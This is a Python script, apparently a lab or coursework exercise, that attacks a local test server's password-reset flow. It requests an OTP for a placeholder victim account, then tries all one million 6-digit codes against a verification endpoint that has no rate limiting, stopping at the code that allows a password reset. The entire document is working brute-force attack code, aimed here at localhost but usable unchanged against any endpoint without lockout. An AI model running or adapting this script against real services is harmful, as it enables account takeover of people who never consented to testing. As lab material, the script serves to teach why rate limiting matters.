"""
Part B(ii) - OTP Brute-Force Script

Attack:  Iterate every 6-digit candidate (000000 – 999999) against the
         /verify-otp endpoint that has no rate-limiting or lockout.
Target:  http://127.0.0.1:5000
"""

import requests   # HTTP library for sending POST requests
import time        # Used to measure elapsed attack time

# ── Configuration ────────────────────────────────────────────────────────────
TARGET_URL = "http://127.0.0.1:5000/verify-otp"   # endpoint under attack
EMAIL      = "victim@example.com"                  # account being attacked
TIMEOUT    = 5                                     # seconds per request

# ── Step 1: Request a fresh OTP so the server has one stored ─────────────────
print("[*] Requesting a fresh OTP from the server...")
r = requests.post(
    "http://127.0.0.1:5000/forgot-otp",
    data={"email": EMAIL},
    timeout=TIMEOUT,
)
print(f"    Server response: {r.status_code} — {r.text.strip()[:80]}")
print("[*] OTP has been generated server-side (check server console).")
print()

# ── Step 2: Brute-force loop ──────────────────────────────────────────────────
print("[*] Starting brute-force — iterating 000000 → 999999 ...")
print("-" * 56)

start_time = time.time()    # record wall-clock start

found_otp  = None           # will hold the correct OTP when discovered
attempts   = 0              # counter for how many candidates we tried

for candidate in range(1_000_000):           # 0 through 999999 inclusive
    otp_str = f"{candidate:06d}"             # zero-pad to exactly 6 digits

    # POST the candidate to the verification endpoint
    response = requests.post(
        TARGET_URL,
        data={
            "email": EMAIL,
            "otp":   otp_str,              # current guess
        },
        timeout=TIMEOUT,
    )

    attempts += 1

    # Progress indicator — print every 10 000 attempts to show progress
    if attempts % 10_000 == 0:
        elapsed = time.time() - start_time
        print(f"    Tried {attempts:>7,} candidates ... ({elapsed:.1f}s elapsed)")

    # ── Success condition ────────────────────────────────────────────────────
    # The server returns HTTP 200 with body "password reset allowed" on match
    if response.status_code == 200 and "password reset allowed" in response.text:
        found_otp = otp_str
        break                              # stop immediately on first hit

# ── Step 3: Report results ────────────────────────────────────────────────────
elapsed_total = time.time() - start_time

print("-" * 56)
if found_otp:
    print(f"[+] SUCCESS!")
    print(f"    Recovered OTP  : {found_otp}")
    print(f"    Attempts made  : {attempts:,}")
    print(f"    Elapsed time   : {elapsed_total:.2f} seconds")
    print(f"    Average rate   : {attempts / elapsed_total:,.0f} requests/second")
    print()
    print(f"[+] Verification — sending confirmed OTP one more time:")
    confirm = requests.post(
        TARGET_URL,
        data={"email": EMAIL, "otp": found_otp},
        timeout=TIMEOUT,
    )
    print(f"    HTTP {confirm.status_code}: {confirm.text.strip()}")
else:
    print("[-] OTP not found in range 000000–999999.")
    print(f"    Elapsed: {elapsed_total:.2f}s  |  Attempts: {attempts:,}")
